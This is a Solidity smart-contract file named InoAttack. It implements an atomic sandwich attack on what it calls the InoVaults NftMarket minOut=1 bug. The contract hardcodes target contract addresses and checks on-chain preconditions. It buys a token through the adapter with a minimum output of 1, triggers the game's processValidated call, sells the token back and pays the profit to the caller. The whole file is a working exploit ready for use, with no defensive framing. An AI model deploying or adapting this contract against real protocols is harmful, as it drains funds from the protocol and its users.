// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}
interface IMarket {
    struct Route { bytes data; address[] refs; }
    function route(address, address) external view returns (Route memory);
    function marketFloorBps() external view returns (uint256);
    function ADAPTER() external view returns (address);
}
interface IAdapter {
    function swapExactIn(address, address, uint256, uint256, address, uint64, bytes calldata) external returns (uint256);
}
interface IGame {
    function processValidated(uint64, uint64) external;
    function deactivated() external view returns (bool);
}
interface IEscrow {
    function rounds(uint64) external view returns (uint64, uint64, uint128, bool);
}

/// @notice Atomic sandwich executor for the InoVaults NftMarket minOut=1 bug.
/// Own-capital only (flashloan variant proven in evidence/ForkEx97.t.sol). No custody of funds between txs.
/// Preconditions are enforced on-chain; if no pending authenticated prefix exists, processValidated reverts
/// and the entire transaction reverts atomically, losing only gas.
contract InoAttack {
    address public constant USDC   = 0x3D7F2C478aAfdB65542BCB44bCeeC05849999d2D;
    address public constant MARKET = 0x681CbdC19d25705A03E71D431CC47693c69f0299;
    address public constant ADAPTER= 0x5FE01caeE2389c9D71ee0F7b26a938167cf21bd4;
    address public constant GAME   = 0x750DFB2EE21e9cEb361fdb7bAe2C74AD8D427a51;
    address public constant ESCROW = 0x4253fbD3c0DbdaD1919F1aAA8e69F63E8A9DeaFa;

    error BadInput();
    error BadState();
    error TransferFailed();
    error NoProfit();
    event AttackDone(uint64 indexed round, uint64 through, uint256 frontIn, uint256 finalUsdc, uint256 profit);

    function attack(uint64 round, uint64 through, uint256 frontIn, address tokenOut) external {
        if (frontIn == 0 || tokenOut == address(0) || tokenOut == USDC) revert BadInput();
        if (IMarket(MARKET).marketFloorBps() != 0) revert BadState();
        if (IMarket(MARKET).ADAPTER() != ADAPTER) revert BadState();
        if (IGame(GAME).deactivated()) revert BadState();
        (uint64 lastSeq, uint64 validated, , bool closed) = IEscrow(ESCROW).rounds(round);
        if (closed || through <= validated || through > lastSeq || through - validated > 100) revert BadState();

        if (!IERC20(USDC).transferFrom(msg.sender, address(this), frontIn)) revert TransferFailed();
        IMarket.Route memory rIn = IMarket(MARKET).route(USDC, tokenOut);
        if (rIn.data.length == 0) revert BadState();
        IMarket.Route memory rOut = IMarket(MARKET).route(tokenOut, USDC);
        if (rOut.data.length == 0) revert BadState();

        if (!IERC20(USDC).transfer(ADAPTER, frontIn)) revert TransferFailed();
        IAdapter(ADAPTER).swapExactIn(USDC, tokenOut, frontIn, 1, address(this), uint64(block.timestamp), rIn.data);

        IGame(GAME).processValidated(round, through);

        uint256 tokenBal = IERC20(tokenOut).balanceOf(address(this));
        if (tokenBal == 0) revert BadState();
        if (!IERC20(tokenOut).transfer(ADAPTER, tokenBal)) revert TransferFailed();
        IAdapter(ADAPTER).swapExactIn(tokenOut, USDC, tokenBal, 1, address(this), uint64(block.timestamp), rOut.data);
        uint256 finalUsdc = IERC20(USDC).balanceOf(address(this));
        if (finalUsdc <= frontIn) revert NoProfit();
        uint256 profit = finalUsdc - frontIn;
        if (!IERC20(USDC).transfer(msg.sender, finalUsdc)) revert TransferFailed();
        emit AttackDone(round, through, frontIn, finalUsdc, profit);
    }
}
